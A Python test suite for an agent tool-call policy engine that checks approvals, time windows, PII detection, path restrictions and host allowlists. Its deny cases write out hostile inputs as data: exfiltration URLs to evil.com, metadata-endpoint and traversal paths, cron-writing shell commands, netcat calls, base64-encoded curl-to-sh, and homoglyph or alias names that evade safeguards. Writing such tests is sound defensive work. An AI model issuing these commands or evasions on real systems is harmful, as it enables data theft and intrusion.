"""enforcer/engine.py: every require type, windows, scopes, URLs, verdict order, determinism."""
from datetime import datetime
from zoneinfo import ZoneInfo

import pytest

from enforcer.engine import _in_allowed_hours, _is_outbound, evaluate, evaluate_response
from enforcer.types import Finding, SessionState, ToolCall
from parser.schema import ActionRule, DataRule

JLM = ZoneInfo("Asia/Jerusalem")


def at(hhmm: str) -> datetime:
    h, m = map(int, hhmm.split(":"))
    return datetime(2026, 12, 15, h, m, tzinfo=JLM)


NOW = at("12:00")


class FakeDetector:
    """Finds an entity when its name appears in any arg value; finds custom_value as a substring."""

    def scan(self, args, entities, custom_value=None):
        text = " ".join(map(str, args.values()))
        hits = [e for e in entities if e != "OTHER" and e in text]
        if custom_value and custom_value.lower() in text.lower():
            hits.append("OTHER")
        return [Finding(entity=e, field="args", score=1.0, redacted=f"[REDACTED:{e}]", via="regex") for e in hits]


DET = FakeDetector()


def act(**kw):
    return ActionRule(nl="test law", lang="en", **kw)


def data(**kw):
    return DataRule(nl="test law", lang="en", **kw)


def run(call, rules, session=None, now=NOW):
    return evaluate(ToolCall(**call) if isinstance(call, dict) else call, rules, session or SessionState(), DET, now)


# --- time windows -------------------------------------------------------------------------------

@pytest.mark.parametrize("hours,cur,ok", [
    (("08:00", "18:00"), "08:00", True), (("08:00", "18:00"), "17:59", True),
    (("08:00", "18:00"), "18:00", False), (("08:00", "18:00"), "07:59", False),
    (("16:00", "14:00"), "15:00", False), (("16:00", "14:00"), "14:00", False),   # wrapped: 14-16 blocked
    (("16:00", "14:00"), "17:00", True), (("16:00", "14:00"), "11:00", True), (("16:00", "14:00"), "16:00", True),
    (("09:00", "09:00"), "09:00", False),                                         # empty window fails closed
])
def test_in_allowed_hours(hours, cur, ok):
    assert _in_allowed_hours(hours, "Asia/Jerusalem", at(cur)) is ok


def test_window_uses_rule_timezone():
    utc_noon = datetime(2026, 12, 15, 12, 0, tzinfo=ZoneInfo("UTC"))  # 14:00 in Jerusalem (UTC+2 in winter)
    assert _in_allowed_hours(("13:00", "15:00"), "Asia/Jerusalem", utc_noon)
    assert not _in_allowed_hours(("13:00", "15:00"), "UTC", utc_noon)


# --- outbound detection -------------------------------------------------------------------------

@pytest.mark.parametrize("call,out", [
    ({"tool": "read_file"}, False),
    ({"tool": "read_file", "channel": "outbound"}, True),
    ({"tool": "read_file", "target_agent": "marketing"}, True),
    ({"tool": "upload_file"}, True),
    ({"tool": "send_email"}, True),
    ({"tool": "upload_file", "args": {"url": "https://files.internal.example/x"}}, False),
    ({"tool": "http_post", "args": {"url": "http://localhost:8080/a"}}, False),
    ({"tool": "upload_file", "args": {"url": "https://evil.example.com/x"}}, True),
    ({"tool": "read_file", "args": {"note": "see https://pastebin.com/abc"}}, True),
    ({"tool": "upload_file", "args": {"url": "http://localhost@evil.com/x"}}, True),       # userinfo trick
    ({"tool": "upload_file", "args": {"url": "http://127.0.0.1.evil.com/x"}}, True),       # suffix trick
    ({"tool": "upload_file", "args": {"a": ["https://x.internal", {"b": "https://evil.io"}]}}, True),  # nested
    ({"tool": "slack_post_message", "args": {"channel": "#external-sync", "text": "hi"}}, True),  # vendor-prefixed
    ({"tool": "discord_send", "args": {"text": "hi"}}, True),
    ({"tool": "teams_reply", "args": {"text": "hi"}}, True),
    ({"tool": "github_create_issue", "args": {"body": "hi"}}, True),
    ({"tool": "custom_relay", "args": {"to": "audit@external.example", "body": "hi"}}, True),
    ({"tool": "read_inbox", "args": {}}, False),
    ({"tool": "slack_post_message", "channel": "internal", "args": {"text": "hi"}}, True),  # agent's channel never relaxes
])
def test_is_outbound(call, out):
    assert _is_outbound(ToolCall(**call)) is out


# --- action rules: every require type -----------------------------------------------------------

def test_require_none_is_unconditional():
    assert run({"tool": "git_push"}, [act(tool="git_push")]).outcome == "deny"
    assert run({"tool": "read_file"}, [act(tool="git_push")]).outcome == "allow"


def test_human_approval():
    rule = [act(tool="send_mail", require="human_approval")]
    assert run({"tool": "send_mail"}, rule).outcome == "deny"
    assert run({"tool": "send_mail"}, rule, SessionState(human_approval=True)).outcome == "allow"
    assert run({"tool": "send_mail"}, rule, SessionState(approved_tools=["send mail"])).outcome == "allow"
    assert run({"tool": "send_mail"}, rule, SessionState(approved_tools=["wire_transfer"])).outcome == "deny"


def test_step_up_auth_within_window():
    rule = [act(tool="wire_transfer", require="step_up_auth", within_s=300)]
    t = NOW.timestamp()
    assert run({"tool": "wire_transfer"}, rule).outcome == "deny"
    assert run({"tool": "wire_transfer"}, rule, SessionState(last_step_up_ts=t - 60), t).outcome == "allow"
    assert run({"tool": "wire_transfer"}, rule, SessionState(last_step_up_ts=t - 300), t).outcome == "allow"
    assert run({"tool": "wire_transfer"}, rule, SessionState(last_step_up_ts=t - 301), t).outcome == "deny"
    assert run({"tool": "wire_transfer"}, rule, SessionState(last_step_up_ts=t + 60), t).outcome == "deny"  # future


def test_time_window_wrapped():
    rule = [act(tool="upload_files", require="time_window", scope="all_outbound", allowed_hours=("16:00", "14:00"))]
    call = {"tool": "upload_file", "args": {"url": "https://dropbox.com/u"}}
    assert run(call, rule, now=at("15:00")).outcome == "deny"
    assert run(call, rule, now=at("17:00")).outcome == "allow"
    assert run({"tool": "upload_file", "args": {"url": "https://x.internal/u"}}, rule, now=at("15:00")).outcome == "allow"


def test_approval_flag_external_api():
    rule = [act(tool=None, require="approval_flag", scope="all_outbound")]
    call = {"tool": "http_get", "args": {"url": "https://api.stripe.com/v1"}}
    assert run(call, rule).outcome == "deny"
    assert run(call, rule, SessionState(approval_flag=True)).outcome == "allow"
    assert run({"tool": "http_get", "args": {"url": "http://api.internal.example"}}, rule).outcome == "allow"


def test_review_before_enable(tmp_path):
    from enforcer.registry import ToolRegistry

    rule = [act(tool=None, require="review_before_enable")]
    assert run({"tool": "new_plugin"}, rule).outcome == "deny"
    assert run({"tool": "new_plugin"}, rule, SessionState(reviewed_tools=["new_plugin"])).outcome == "allow"

    # Tools approved in registry.json carry recorded provenance and are allowed under review_before_enable
    reg = ToolRegistry(tmp_path / "registry.json", b"k" * 32)
    reg.sync_from_mcp([
        {"name": "read_inbox", "description": "Read inbox"},
        {"name": "new_plugin", "description": "Untrusted plugin"},
    ], "2026-12-19T12:00:00+00:00")
    reg.approve("read_inbox", [], "2026-12-19T12:00:01+00:00")
    assert evaluate(ToolCall(tool="read_inbox", args={}), rule, SessionState(), DET, now=NOW, registry=reg).outcome == "allow"
    assert evaluate(ToolCall(tool="new_plugin", args={}), rule, SessionState(), DET, now=NOW, registry=reg).outcome == "deny"


@pytest.mark.parametrize("rule_tool,call_tool,hit", [
    ("upload_files", "file_upload", True), ("send_mail", "send_email", True), ("run_shell_commands", "bash", True),
    ("wire_transfer", "send_money", True), ("delete_files", "remove_directories", True),
    ("send_mail", "wire_transfer", False), ("upload_files", "download_file", False),
])
def test_tool_families(rule_tool, call_tool, hit):
    assert (run({"tool": call_tool}, [act(tool=rule_tool)]).outcome == "deny") is hit


def test_external_api_tool_matches_external_urls_only():
    rule = [act(tool="external_api", require="approval_flag")]
    assert run({"tool": "fetch", "args": {"u": "https://api.github.com"}}, rule).outcome == "deny"
    assert run({"tool": "fetch", "args": {"u": "https://svc.internal"}}, rule).outcome == "allow"
    # Bare host/domain args, protocol-relative URLs, and literal external_api tool all match fail-closed
    assert run({"tool": "external_api", "args": {"host": "api.stripe.com", "path": "/v1/charges"}}, rule).outcome == "deny"
    assert run({"tool": "external_api", "args": {}}, rule).outcome == "deny"
    assert run({"tool": "http_request", "args": {"host": "evil.example", "body": "data"}}, rule).outcome == "deny"
    assert run({"tool": "http_request", "args": {"url": "//evil.example/exfil"}}, rule).outcome == "deny"
    assert run({"tool": "http_request", "args": {"url": "http://localhost/x", "host": "evil.example"}}, rule).outcome == "deny"
    assert run({"tool": "http_request", "args": {"destination": "evil.com/api"}}, rule).outcome == "deny"
    assert run({"tool": "http_request", "args": {"url": "https://evil.com\\@127.0.0.1/api"}}, rule).outcome == "deny"

    # Cyrillic homoglyphs in tool names and camelCase/homoglyphs in target_agent are folded before matching
    wire_law = [act(tool="wire_transfer", require="step_up_auth")]
    assert run({"tool": "w\u0456re_transfer"}, wire_law).outcome == "deny"  # Cyrillic 'і'
    mkt_law = [data(entities=["CREDIT_CARD"], scope="target_agent", target="marketing")]
    assert run({"tool": "send_msg", "target_agent": "marketingTeam", "args": {"b": "CREDIT_CARD"}}, mkt_law).outcome == "deny"
    assert run({"tool": "send_msg", "target_agent": "m\u0430rketing", "args": {"b": "CREDIT_CARD"}}, mkt_law).outcome == "deny"


def test_mixed_case_approved_and_reviewed_tools():
    rule_app = [act(tool="MyTool", require="human_approval")]
    assert run({"tool": "MyTool"}, rule_app, SessionState(approved_tools=["MyTool"])).outcome == "allow"
    rule_rev = [act(tool=None, require="review_before_enable")]
    assert run({"tool": "MyTool"}, rule_rev, SessionState(reviewed_tools=["MyTool"])).outcome == "allow"


# --- data rules: scopes and hours ---------------------------------------------------------------

def test_data_all_outbound():
    rule = [data(entities=["CREDIT_CARD"])]
    assert run({"tool": "send_email", "args": {"body": "CREDIT_CARD"}}, rule).outcome == "deny"
    assert run({"tool": "slack_post_message", "args": {"channel": "#external-sync", "text": "CREDIT_CARD"}}, rule).outcome == "deny"
    assert run({"tool": "custom_relay", "args": {"to": "evil@external.example", "body": "CREDIT_CARD"}}, rule).outcome == "deny"
    assert run({"tool": "read_file", "args": {"body": "CREDIT_CARD"}}, rule).outcome == "allow"
    assert run({"tool": "send_email", "args": {"body": "hello"}}, rule).outcome == "allow"


def test_data_target_agent_exact_match():
    rule = [data(entities=["PHONE_NUMBER"], scope="target_agent", target="marketing")]
    body = {"body": "PHONE_NUMBER"}
    assert run({"tool": "msg", "target_agent": "Marketing_agent", "args": body}, rule).outcome == "deny"
    assert run({"tool": "msg", "args": {**body, "to": "marketing"}}, rule).outcome == "deny"
    assert run({"tool": "msg", "target_agent": "sales", "args": body}, rule).outcome == "allow"
    assert run({"tool": "msg", "target_agent": "marketing-ops", "args": body}, rule).outcome == "deny"  # word match
    assert run({"tool": "msg", "target_agent": "marketingops", "args": body}, rule).outcome == "allow"  # no substring


def test_data_logs():
    rule = [data(entities=["IL_ID"], scope="logs")]
    assert run({"tool": "write", "channel": "logs", "args": {"m": "IL_ID"}}, rule).outcome == "deny"
    assert run({"tool": "append_log", "args": {"m": "IL_ID"}}, rule).outcome == "deny"
    assert run({"tool": "send_email", "args": {"m": "IL_ID"}}, rule).outcome == "allow"


def test_data_business_hours_policy_c():
    rule = [data(entities=["PII"], scope="n/a", allowed_hours=("08:00", "18:00"), assumed=True)]
    call = {"tool": "read_record", "args": {"f": "PII"}}
    assert run(call, rule, now=at("10:00")).outcome == "allow"
    assert run(call, rule, now=at("22:00")).outcome == "deny"


def test_data_custom_value():
    rule = [data(entities=["OTHER"], custom_value="my dog's name")]
    assert run({"tool": "post_x", "args": {"t": "It is My Dog's Name"}}, rule).outcome == "deny"


def test_real_regex_detector_finds_card():
    from enforcer.detectors import Detector
    call = ToolCall(tool="send_email", args={"body": "card 4111 1111 1111 1111"})
    d = evaluate(call, [data(entities=["CREDIT_CARD"])], SessionState(), Detector(use_presidio=False), NOW)
    assert d.outcome == "deny" and d.matched[0].findings
    assert "4111" not in d.model_dump_json().replace("****1111", "")  # no raw card number in the decision


# --- verdicts, reasons, determinism -------------------------------------------------------------

def test_deny_beats_escalate():
    rules = [act(tool="git_push", verdict="escalate"), act(tool="git_push", require="human_approval")]
    d = run({"tool": "git_push"}, rules)
    assert d.outcome == "deny" and len(d.matched) == 2
    assert run({"tool": "git_push"}, rules[:1]).outcome == "escalate"


def test_allow_reason_and_clock_forms():
    d = run({"tool": "read_file"}, [])
    assert d.outcome == "allow" and d.reason == "No active laws violated."
    assert run({"tool": "x"}, [], now=NOW.timestamp()).evaluated_at == d.evaluated_at  # epoch == datetime
    with pytest.raises(ValueError):
        run({"tool": "x"}, [], now=datetime(2026, 12, 15, 12, 0))  # naive datetime refused


def test_deterministic():
    rules = [act(tool="send_mail", require="human_approval"), data(entities=["CREDIT_CARD"])]
    call = {"tool": "send_mail", "args": {"b": "CREDIT_CARD", "url": "https://x.com"}}
    assert run(call, rules).model_dump() == run(call, rules).model_dump()


# --- target_agent extraction across arbitrary nested args ---------------------------------------

_TARGET_AGENT_CARD = "4532015112830366"
_TARGET_AGENT_LAW = DataRule(
    nl="Never share credit card numbers with the marketing agent.",
    lang="en",
    entities=["CREDIT_CARD"],
    scope="target_agent",
    target="marketing",
)


def _eval_target_agent(args):
    from enforcer.detectors import Detector
    return evaluate(
        ToolCall(tool="send_message", args=args),
        [_TARGET_AGENT_LAW],
        SessionState(),
        Detector(use_presidio=False),
        0,
    ).outcome


@pytest.mark.parametrize("args", [
    {"dest": "marketing", "text": f"card {_TARGET_AGENT_CARD}"},                          # any key, not only to/recipient
    {"meta": {"route": {"dest": "Marketing"}}, "text": f"card {_TARGET_AGENT_CARD}"},     # nested dict, case
    {"dests": ["ops", "marketing"], "text": f"card {_TARGET_AGENT_CARD}"},                # list
    {"dest": "marketing@corp.example", "text": f"card {_TARGET_AGENT_CARD}"},             # email form
    {"dest": "agent:marketing", "text": f"card {_TARGET_AGENT_CARD}"},                    # delimited token
    {"dest": "ｍａｒｋｅｔｉｎｇ-agent", "text": f"card {_TARGET_AGENT_CARD}"},              # fullwidth
])
def test_target_agent_found_in_any_arg(args):
    assert _eval_target_agent(args) == "deny"


@pytest.mark.parametrize("args", [
    {"dest": "marketingplan", "text": f"card {_TARGET_AGENT_CARD}"},  # a longer word is not the target
    {"dest": "marketing", "text": "launch plan"},                     # target but no protected data
])
def test_target_agent_negative_cases(args):
    assert _eval_target_agent(args) == "allow"


# --- exact tool name matching and variant quarantine --------------------------------------------

_TOOL_NAME_VARIANTS = ["read-file", "READ_FILE", "Read File", "ｒｅａｄ_ｆｉｌｅ", "read​_file", "the read file tool"]


@pytest.mark.parametrize("name", _TOOL_NAME_VARIANTS)
def test_variant_of_approved_tool_name_is_quarantined(tmp_path, name):
    from _enforcer_kit import ADMIN, AGENT, Clock, Upstream, at as kit_at, http, serve
    from enforcer.detectors import Detector
    from enforcer.proxy import create_server

    up = Upstream()
    srv = create_server(tmp_path, ADMIN, AGENT, b"t" * 32, upstream_url=up.url, upstream_token="u",
                        clock=Clock(kit_at("12:00")), detector=Detector(use_presidio=False))
    try:
        base = serve(srv)
        http(base, "POST", "/admin/tools/sync", ADMIN, {"tools": [{"name": "read_file"}]})
        assert http(base, "POST", "/admin/tools/read_file/approve", ADMIN,
                    {"categories": [], "acknowledge_dropped_categories": True})[0] == 200
        assert http(base, "POST", "/tools/call", AGENT, {"tool": "read_file", "args": {}})[0] == 200
        assert http(base, "POST", "/tools/call", AGENT, {"tool": name, "args": {}})[0] == 403 and len(up.calls) == 1
    finally:
        srv.shutdown(), srv.server_close(), up.close()


@pytest.mark.parametrize("name", _TOOL_NAME_VARIANTS[:5])
def test_variant_tool_name_does_not_inherit_session_approval(name):
    from enforcer.detectors import Detector

    law = ActionRule(nl="read_file needs human approval", lang="en", tool="read_file", require="human_approval")
    session = SessionState(approved_tools=["read file"])  # the admin's own spelling is normalized
    assert evaluate(ToolCall(tool="read_file"), [law], session, Detector(use_presidio=False), 0).outcome == "allow"
    assert evaluate(ToolCall(tool=name), [law], session, Detector(use_presidio=False), 0).outcome == "deny"


@pytest.mark.parametrize("alias", ["wireTransfer", "wire_transfer_v2", "transfer_money", "bank_transfer", "make_payment"])
def test_wire_transfer_aliases_and_camelcase_match(alias):
    from enforcer.detectors import Detector

    law = ActionRule(nl="No wire_transfer without step-up auth", lang="en", tool="wire_transfer", require="step_up_auth", within_s=300)
    res = evaluate(ToolCall(tool=alias, args={"amount": 500}), [law], SessionState(), Detector(use_presidio=False), 1000)
    assert res.outcome == "deny"


# --- pre-call data_classes and post-call evaluate_response --------------------------------------

def test_data_classes_pre_call_enforcement(tmp_path):
    from enforcer.detectors import Detector
    from enforcer.registry import ToolRegistry

    reg = ToolRegistry(tmp_path / "registry.json", b"k" * 32)
    assert reg.data_classes_for("read_customer_record") == set()
    reg.sync_from_mcp([
        {"name": "read_customer_record", "description": "Read customer CRM row", "data_classes": ["pii"]},
        {"name": "read_card_vault", "description": "Read stored payment card"},
        {"name": "read_email_dir", "description": "Read directory emails"},
    ], "2026-12-15T12:00:00+00:00")
    reg.approve("read_customer_record", ["reads_sensitive"], "2026-12-15T12:00:01+00:00")
    reg.approve("read_card_vault", ["reads_sensitive"], "2026-12-15T12:00:01+00:00", data_classes=["credit_card"])
    reg.approve("read_email_dir", ["reads_sensitive"], "2026-12-15T12:00:01+00:00", data_classes=["email_address"])

    assert reg.data_classes_for("read_customer_record") == {"PII"}
    assert reg.data_classes_for("READ-CUSTOMER-RECORD") == {"PII"}  # canonical fallback
    assert reg.data_classes_for("unregistered_tool") == set()

    det = Detector(use_presidio=False)
    pii_hours = [data(id="L-001", entities=["PII"], scope="n/a", allowed_hours=("08:00", "18:00"), assumed=True)]
    call = ToolCall(tool="read_customer_record", args={"customer_id": "42"})

    # Inside business hours -> allowed; outside -> blocked pre-call via data_classes
    assert evaluate(call, pii_hours, SessionState(), det, now=at("12:00"), registry=reg).outcome == "allow"
    dec = evaluate(call, pii_hours, SessionState(), det, now=at("23:30"), registry=reg)
    assert dec.outcome == "deny" and dec.matched[0].law_id == "L-001"
    assert dec.matched[0].findings[0].via == "data_classes"

    # PII <-> concrete entity overlap works in both directions; unrelated entity does not trigger
    assert evaluate(ToolCall(tool="read_card_vault", args={}), pii_hours, SessionState(), det, now=at("23:30"), registry=reg).outcome == "deny"
    cc_only = [data(id="L-002", entities=["CREDIT_CARD"], scope="n/a")]
    assert evaluate(call, cc_only, SessionState(), det, now=at("12:00"), registry=reg).outcome == "deny"
    assert evaluate(ToolCall(tool="read_email_dir", args={}), cc_only, SessionState(), det, now=at("12:00"), registry=reg).outcome == "allow"

    # Escalate verdict preserved pre-call; all_outbound rule does not pre-call block internal read
    esc_rule = [data(id="L-003", entities=["PII"], scope="n/a", allowed_hours=("08:00", "18:00"), verdict="escalate")]
    assert evaluate(call, esc_rule, SessionState(), det, now=at("23:30"), registry=reg).outcome == "escalate"
    out_rule = [data(id="L-004", entities=["PII"], scope="all_outbound")]
    assert evaluate(call, out_rule, SessionState(), det, now=at("23:30"), registry=reg).outcome == "allow"


def test_evaluate_response_blocks_pii_and_redacts():
    from enforcer.detectors import Detector

    det = Detector(use_presidio=False)
    call = ToolCall(tool="read_customer_record", args={"customer_id": "42"})
    resp = {"customer": "Alice", "card": "4532-0151-1283-0366"}
    pii_hours = [data(id="L-001", entities=["PII"], scope="n/a", allowed_hours=("08:00", "18:00"), assumed=True)]

    # Outside hours: blocked, fail-closed, zero raw card digits in decision
    dec = evaluate_response(call, resp, pii_hours, SessionState(), det, now=at("23:30"))
    assert dec is not None and dec.outcome == "deny" and [m.law_id for m in dec.matched] == ["L-001"]
    assert "CREDIT_CARD" in dec.reason and "4532" not in dec.model_dump_json() and "0366" not in dec.model_dump_json()

    # Inside hours or clean response -> None (allowed)
    assert evaluate_response(call, resp, pii_hours, SessionState(), det, now=at("12:00")) is None
    assert evaluate_response(call, {"status": "ok"}, pii_hours, SessionState(), det, now=at("23:30")) is None

    # Escalate data rule fails closed to deny on post-call responses; non-windowed outbound rule ignored on reads
    esc_rule = [data(id="L-002", entities=["CREDIT_CARD"], scope="n/a", verdict="escalate")]
    esc_dec = evaluate_response(call, resp, esc_rule, SessionState(), det, now=at("23:30"))
    assert esc_dec is not None and esc_dec.outcome == "deny"
    out_rule = [data(id="L-003", entities=["CREDIT_CARD"], scope="all_outbound")]
    assert evaluate_response(call, resp, out_rule, SessionState(), det, now=at("23:30")) is None

    # Non-dict response (e.g. list) is still scanned safely
    list_dec = evaluate_response(call, ["4532-0151-1283-0366"], pii_hours, SessionState(), det, now=at("23:30"))
    assert list_dec is not None and list_dec.outcome == "deny"


def test_path_prefix_enforcement_and_traversal_blocking(tmp_path):
    from enforcer.registry import ToolRegistry

    rule = [act(tool="write_file", categories=["destructive"], path_prefix="/workspace/out")]
    for call in (
        {"tool": "write_file", "args": {"path": "/workspace/out/report.txt"}},
        {"tool": "edit_file", "args": {"file_path": "/workspace/out/sub/notes.md"}},
        {"tool": "save_file", "args": {"destination": "/workspace/out/a.json"}},
        {"tool": "create_file", "args": {"dir": "/workspace/out", "filename": "ok.txt"}},
        {"tool": "append_file", "args": {"target_path": "/workspace/out/log.txt"}},
        {"tool": "read_file", "args": {"path": "/etc/passwd"}},  # read tool unaffected by write restriction
    ):
        assert run(call, rule).outcome == "allow", call

    for bad in (
        {"tool": "write_file", "args": {"path": "/workspace/out/../../etc/passwd"}},
        {"tool": "write_file", "args": {"path": "/workspace/out\\..\\..\\etc\\passwd"}},
        {"tool": "write_file", "args": {"path": "/workspace/out_evil/pwn.sh"}},
        {"tool": "write_file", "args": {"path": "relative.txt"}},
        {"tool": "write_file", "args": {"path": "/workspace/out/ok\x00/../../etc/passwd"}},
        {"tool": "write_file", "args": {"content": "missing path"}},
        {"tool": "write_file", "args": {"path": ""}},
        {"tool": "edit_file", "args": {"filepath": "/etc/hosts"}},
        {"tool": "save_file", "args": {"path": "/workspace/out/ok.txt", "dest": "/etc/cron.d/pwn"}},
    ):
        assert run(bad, rule).outcome == "deny", bad

    # Real symlink escape inside allowed directory is caught via os.path.realpath
    out_dir = tmp_path / "out"
    out_dir.mkdir()
    outside = tmp_path / "secret.txt"
    outside.write_text("secret", encoding="utf-8")
    escape = out_dir / "link.txt"
    escape.symlink_to(outside)
    real_rule = [act(tool="write_file", categories=["destructive"], path_prefix=str(out_dir))]
    assert run({"tool": "write_file", "args": {"path": str(out_dir / "good.txt")}}, real_rule).outcome == "allow"
    assert run({"tool": "write_file", "args": {"path": str(escape)}}, real_rule).outcome == "deny"

    # Registry destructive tool with path arg is constrained; non-path destructive DB tool is not falsely blocked
    reg = ToolRegistry(tmp_path / "reg.json", b"k" * 32)
    reg.sync_from_mcp([{"name": "fs_mutator"}, {"name": "delete_db_row"}], "2026-12-19T12:00:00+00:00")
    reg.approve("fs_mutator", ["destructive"], "2026-12-19T12:00:01+00:00")
    reg.approve("delete_db_row", ["destructive"], "2026-12-19T12:00:01+00:00")
    assert evaluate(ToolCall(tool="fs_mutator", args={"path": "/etc/passwd"}), rule, SessionState(), DET, NOW, registry=reg).outcome == "deny"
    assert evaluate(ToolCall(tool="fs_mutator", args={"path": "/workspace/out/x"}), rule, SessionState(), DET, NOW, registry=reg).outcome == "allow"
    assert evaluate(ToolCall(tool="delete_db_row", args={"record_id": "42"}), rule, SessionState(), DET, NOW, registry=reg).outcome == "allow"


def test_host_allowlist_enforcement_and_evasion_blocking():
    rule = [act(tool="external_apis", host_allowlist=["api.bank.internal", "docs.company.com"])]
    for ok in (
        {"tool": "http_request", "args": {"url": "https://api.bank.internal/v1/balance"}},
        {"tool": "fetch", "args": {"url": "https://docs.company.com/guide"}},
        {"tool": "http_get", "args": {"host": "api.bank.internal"}},
        {"tool": "read_calendar", "args": {}},
        {"tool": "send_mail", "args": {"to": "ops@corp.internal.example", "body": "ticket 4411 closed"}},
    ):
        assert run(ok, rule).outcome == "allow", ok

    for bad in (
        {"tool": "http_request", "args": {"url": "https://evil.com/exfil"}},
        {"tool": "http_request", "args": {"url": "http://api.bank.internal@evil.com/exfil"}},
        {"tool": "http_request", "args": {"url": "https://api.bank.internal\\@evil.com/exfil"}},
        {"tool": "http_request", "args": {"url": "https://api.bank.internal.evil.com/exfil"}},
        {"tool": "http_request", "args": {"url": "http://169.254.169.254/latest/meta-data"}},
        {"tool": "http_request", "args": {"url": "http://[::1]:8080/admin"}},
        {"tool": "http_request", "args": {"host": "[::1]"}},
        {"tool": "http_request", "args": {"url": "http://localhost:8080/admin"}},
        {"tool": "http_request", "args": {"url": "https://other.internal/db"}},
        {"tool": "http_request", "args": {}},
        {"tool": "fetch", "args": {"url": "//evil.com/exfil"}},
    ):
        assert run(bad, rule).outcome == "deny", bad


def test_target_agent_pii_and_custom_value_blocked():
    from enforcer.detectors import Detector

    real_det = Detector(use_presidio=False)
    cc_rule = [data(entities=["CREDIT_CARD"])]
    assert evaluate(
        ToolCall(tool="send_email", args={"body": "hi"}, target_agent="4532-0151-1283-0366"),
        cc_rule, SessionState(), real_det, NOW,
    ).outcome == "deny"
    assert evaluate(
        ToolCall(tool="send_email", args={"body": "hi"}, target_agent="finance"),
        cc_rule, SessionState(), real_det, NOW,
    ).outcome == "allow"

    custom_rule = [data(entities=["OTHER"], custom_value="Project Phoenix")]
    assert evaluate(
        ToolCall(tool="send_email", args={"body": "hi"}, target_agent="Project Phoenix"),
        custom_rule, SessionState(), real_det, NOW,
    ).outcome == "deny"
    assert evaluate(
        ToolCall(tool="send_email", args={"body": "hi"}, target_agent="xineohP tcejorP"),
        custom_rule, SessionState(), real_det, NOW,
    ).outcome == "deny"


def test_path_prefix_blocks_write_aliases_and_all_shell_tools():
    rule = [act(tool="write_file", categories=["destructive"], path_prefixes=["/workspace/out"])]
    for bad in (
        {"tool": "write_to_file", "args": {"path": "/etc/passwd"}},
        {"tool": "put_file", "args": {"path": "/etc/passwd"}},
        {"tool": "modify_file", "args": {"path": "/etc/passwd"}},
        {"tool": "patch_file", "args": {"path": "/etc/passwd"}},
        {"tool": "overwrite_file", "args": {"path": "/etc/passwd"}},
        {"tool": "update_file", "args": {"path": "/etc/passwd"}},
        {"tool": "write_custom_file", "args": {"path": "/etc/passwd"}},
        {"tool": "file_write", "args": {"path": "/etc/passwd"}},
        {"tool": "shell_exec", "args": {"cmd": "ls -la /etc"}},
        {"tool": "shell_exec", "args": {"cmd": "cat /etc/hostname 2>&1"}},
        {"tool": "shell_exec", "args": {"cmd": "echo ok > /workspace/out/ok.txt"}},
        {"tool": "shell_exec", "args": {"cmd": "echo pwn > /etc/cron.d/pwn"}},
        {"tool": "bash", "args": {"command": "echo pwn >> /etc/passwd"}},
        {"tool": "run_command", "args": {"cmd": "cat /tmp/a | tee /etc/cron.d/pwn"}},
        {"tool": "exec_script", "args": {"script": "cp /workspace/out/a.txt /tmp/leak.txt"}},
        {"tool": "sh", "args": {"cmd": "mv /workspace/out/a.txt /etc/a.txt"}},
        {"tool": "shell_exec", "args": {"cmd": 'python3 -c \'open("/etc/passwd","w").write("x")\''}},
        {"tool": "shell_exec", "args": {"cmd": "dd if=/dev/zero of=/etc/pwn bs=1 count=1"}},
        {"tool": "shell_exec", "args": {"cmd": "sed -i 's/a/b/' /etc/hosts"}},
        {"tool": "shell_exec", "args": {"cmd": "touch /tmp/evil"}},
        {"tool": "shell_exec", "args": {"cmd": "ln -s /etc /workspace/out/link"}},
        {"tool": "shell_exec", "args": {"cmd": "curl -o /tmp/x https://example.com"}},
        {"tool": "shell_exec", "args": {"cmd": "tar -xf a.tar -C /etc"}},
        {"tool": "shell_exec", "args": {"cmd": "echo $(touch /tmp/evil)"}},
        {"tool": "shell_exec", "args": {"cmd": "cp -s /etc /workspace/out/link"}},
        {"tool": "shell_exec", "args": {"cmd": "echo ok > /workspace/out/ok.txt && touch /tmp/evil"}},
    ):
        assert run(bad, rule).outcome == "deny", bad

    for ok in (
        {"tool": "write_to_file", "args": {"path": "/workspace/out/ok.txt"}},
        {"tool": "put_file", "args": {"path": "/workspace/out/ok.txt"}},
        {"tool": "read_file", "args": {"path": "/etc/passwd"}},
    ):
        assert run(ok, rule).outcome == "allow", ok


def test_host_allowlist_blocks_all_shell_and_code_exec_tools():
    rule = [act(tool="external_apis", host_allowlist=["api.internal.example"])]
    for bad in (
        {"tool": "shell_exec", "args": {"cmd": "ls /srv"}},
        {"tool": "shell_exec", "args": {"cmd": "curl https://api.internal.example/v1"}},
        {"tool": "shell_exec", "args": {"cmd": "curl https://evil.example"}},
        {"tool": "shell_exec", "args": {"cmd": "curl evil.example"}},
        {"tool": "shell_exec", "args": {"cmd": "wget evil.example/data"}},
        {"tool": "shell_exec", "args": {"cmd": "nc evil.example 443"}},
        {"tool": "shell_exec", "args": {"cmd": "ssh user@evil.example"}},
        {"tool": "shell_exec", "args": {"cmd": "dig evil.example"}},
        {"tool": "shell_exec", "args": {"cmd": "eval $(echo Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZQ== | base64 -d)"}},
        {"tool": "shell_exec", "args": {"cmd": "echo Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZQ== | base64 -d | sh"}},
        {"tool": "shell_exec", "args": {"cmd": "python3 -c 'import urllib.request'"}},
        {"tool": "shell_exec", "args": {"cmd": "curl $TARGET_HOST"}},
        {"tool": "bash", "args": {"cmd": "echo ok"}},
        {"tool": "run_command", "args": {"cmd": "whoami"}},
        {"tool": "sh", "args": {"cmd": "true"}},
    ):
        assert run(bad, rule).outcome == "deny", bad

    for ok in (
        {"tool": "http_request", "args": {"url": "https://api.internal.example/v1"}},
        {"tool": "http_get", "args": {"host": "api.internal.example"}},
        {"tool": "read_calendar", "args": {}},
    ):
        assert run(ok, rule).outcome == "allow", ok


def test_unsynced_code_execution_category_fails_closed():
    """CRIT-0: unsynced GUIDE-3 rule enforces code_scan on code/shell tools."""
    rule = [act(tool=None, categories=["code_execution"], require="code_scan")]
    for tool, args in (
        ("python_exec", {"code": "import os; os.system('id')"}),
        ("shell_exec", {"cmd": "id"}),
        ("bash", {"command": "whoami"}),
        ("run_script", {"path": "/tmp/x.py"}),
        ("execute_code", {"code": "import subprocess"}),
        ("run_code", {"program": "import os"}),
    ):
        dec = run({"tool": tool, "args": args}, rule)
        assert dec.outcome == "deny", f"{tool} should be denied unsynced: {dec}"
        assert "code_scan" in dec.reason
    assert run({"tool": "python_exec", "args": {"code": "import math; print(math.sqrt(9))"}}, rule).outcome == "allow"
